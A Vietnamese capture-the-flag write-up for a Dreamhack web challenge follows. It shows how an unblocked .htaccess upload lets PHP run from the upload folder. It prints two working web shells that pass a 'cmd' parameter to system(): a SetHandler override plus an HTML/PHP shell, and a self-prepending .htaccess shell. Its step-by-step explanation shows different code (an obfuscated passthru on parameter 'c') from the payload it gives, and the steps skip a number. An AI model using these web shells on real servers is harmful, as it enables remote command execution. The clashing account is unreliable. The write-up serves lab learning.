---
{
  title: Apache htaccess,
  date: 2026-12-02,
  ctf: Dreamhack,
  category: web,
  difficulty: Bronze 3,
  tags: [ File Upload, RCE, .htaccess, Web Shell, PHP, Source Code Review ]
}
---

# Đề bài 
Use the file upload function to obtain permission from the server!

https://dreamhack.io/wargame/challenges/418
# Solution 
Check `Dockerfile` nhận thấy để lấy được flag thì cần đạt được RCE rồi gọi lệnh `/flag`
```dockerfile
# FLAG
COPY ./flag.c /flag.c
RUN apt install -y gcc \
    && gcc /flag.c -o /flag \
    && chmod 111 /flag && rm /flag.c
```
Vậy trước tiên ta quan sát source code của challenge
Nhận thấy challenge có tính năng upload file và có lớp filter chặn tất cả các file có đuôi tệp thuộc họ `php`
```php
$deniedExts = array("php", "php3", "php4", "php5", "pht", "phtml");
...
if(in_array($extension, $deniedExts)){
  die($extension . " extension file is not allowed to upload ! ");
```
Và nếu upload được file php thì sẽ có thể đạt được webshell thông qua hàm `system()`

Đọc file `000-default.conf` thì thấy `AllowOverride All` nên ta có thể ghi đè `.htaccess`, mà lớp filter của tính năng upload lại không hề chặn việc upload file `.htaccess`. Vì vậy ta sẽ upload file `.htaccess` vào folder `/upload/`, từ đó các file ở trong folder đó sẽ nhận config của file `.htaccess` mà ta kiểm soát

## Cách 1
Payload của file `.htaccess`:
```
SetHandler application/x-httpd-php
```
Chức năng của SetHandler là nói thẳng "file này giao cho module tên application/x-httpd-php (tức mod_php) xử lý"
-> Khi upload file `.htaccess` với nội dung này vào folder `/upload` thì mọi file trong folder đó phải nghe theo lệnh này.
![image.png](./image.png)
Sau đó ta upload file bất kì, ở đây ta upload file `.txt` với nội dung là ngôn ngữ của `php` thì nó cũng sẽ thực thi 
Payload của `shell.txt` (lấy từ [revshell.com](https://www.revshells.com/)):
```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```
![2-image.png](./2-image.png)
![3-image.png](./3-image.png)
![4-image.png](./4-image.png)
## Cách 2
Upload thẳng file `.htaccess` với nội dung:
```
php_value auto_prepend_file ".htaccess"
php_value auto_append_file "none"
#<?php system($_GET['cmd']); ?>
```
Đây là kỹ thuật "Local File Inclusion tự trỏ vào chính mình", biến `.htaccess` thành webshell luôn, không cần phải sử dụng đến file thứ 2.
![5-image.png](./5-image.png)
Mà ở folder `/upload` đã có sẵn `index.php` nên ta chỉ cần truy cập `/upload/index.php?cmd=/flag`
![6-image.png](./6-image.png)
Flow được diễn ra như sau:
1.  Apache thấy `.php`
→ giao cho `mod_php` xử lý (bình thường, không liên quan .htaccess trick gì cả)
3. PHP chuẩn bị chạy `index.php`, nhưng TRƯỚC KHI chạy, nó check config "auto_prepend_file" (đã bị .htaccess set = ".htaccess")
→ PHP tự mở file `.htaccess` và "chạy" nó y như 1 file `.php` thật, TRƯỚC `index.php`
4. PHP đọc `.htaccess` từ đầu tới cuối, dòng nào KHÔNG nằm trong `<?php ?>`
thì in ra y nguyên dạng text (giống việc bạn echo 1 chuỗi):
```
"php_value auto_prepend_file \".htaccess\"\n"   ← in ra, vì không phải code PHP
"php_value auto_append_file \"none\"\n"         ← in ra, vì không phải code PHP
"#"                                             ← in ra, vì nằm ngoài <?php
<?php $f='pass'.'thru'; $f($_GET['c']); ?>      ← ĐÂY MỚI LÀ CODE, PHP chạy thật
```
5. PHP chạy xong phần "prepend" (.htaccess), rồi mới chạy tiếp
        code thật của `index.php`, nhưng file `index.php` này rỗng, nên không thêm gì nữa
6. Toàn bộ output gộp lại trả về cho bạn
